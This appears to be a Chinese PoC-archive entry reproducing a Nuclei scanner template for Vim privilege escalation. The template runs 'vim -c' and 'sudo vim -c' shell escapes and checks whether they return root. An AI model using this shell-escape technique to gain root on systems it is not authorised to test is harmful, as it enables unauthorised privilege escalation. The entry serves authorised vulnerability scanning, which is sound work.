---
title: 'privesc-vim: Vim - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Vim
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-vim.yaml
biupoc_url: https://poc.biu.life/ti/n9lYYvTe5H3LVhsCcFO3uXp75AcLDTY4ScdxAK15vRN-r2v9tltMhVZPp01PO6WAoRKCl8CrG0EUJYj3xMU
references:
- https://gtfobins.org/gtfobins/vim/
- https://systemweakness.com/privilege-escalation-through-vim-1a6524a10cea
- https://hoop.dev/blog/privilege-escalation-in-vim-a-simple-path-to-root
- https://medium.com/@pankajaditya/privilege-escalation-capabilities-6c345a07ed82
- https://juggernaut-sec.com/capabilities/
- https://unix.stackexchange.com/questions/497771/privilege-escalation-with-sudo-vim
- https://web-wilke.de/use-vi-vim-for-privilege-escalation/
- https://pentestlab.blog/tag/vim/
- https://github.com/Muhammd/Awesome-Payloads/blob/master/Methodology%20and%20Resources/Linux%20-%20Privilege%20Escalation.md
---

# privesc-vim: Vim - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/n9lYYvTe5H3LVhsCcFO3uXp75AcLDTY4ScdxAK15vRN-r2v9tltMhVZPp01PO6WAoRKCl8CrG0EUJYj3xMU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Vim
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Vim is a highly configurable, modal text editor based on the vi editor.

## PoC

```yaml
id: privesc-vim

info:
  name: Vim - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    Vim is a highly configurable, modal text editor based on the vi editor.
  reference:
    - https://gtfobins.github.io/gtfobins/vim/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,vim,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      vim -c '!whoami'

  - engine:
      - sh
      - bash
    source: |
      sudo vim -c '!whoami'

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4a0a00473045022100e48b5cbc8de2580f705670e12b7323e839dbe936de0868445a43e927aa049b9f0220370a556d8f4e7308bc742cbf16a52e63eb4f383f1c71611cd2d3732bfc8bd70e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-vim-vim-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-vim-vim-privilege-escalation.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-vim.yaml
- https://gtfobins.org/gtfobins/vim/
- https://systemweakness.com/privilege-escalation-through-vim-1a6524a10cea
- https://hoop.dev/blog/privilege-escalation-in-vim-a-simple-path-to-root
- https://medium.com/@pankajaditya/privilege-escalation-capabilities-6c345a07ed82
- https://juggernaut-sec.com/capabilities/
- https://unix.stackexchange.com/questions/497771/privilege-escalation-with-sudo-vim
- https://web-wilke.de/use-vi-vim-for-privilege-escalation/
- https://pentestlab.blog/tag/vim/
- https://github.com/Muhammd/Awesome-Payloads/blob/master/Methodology%20and%20Resources/Linux%20-%20Privilege%20Escalation.md
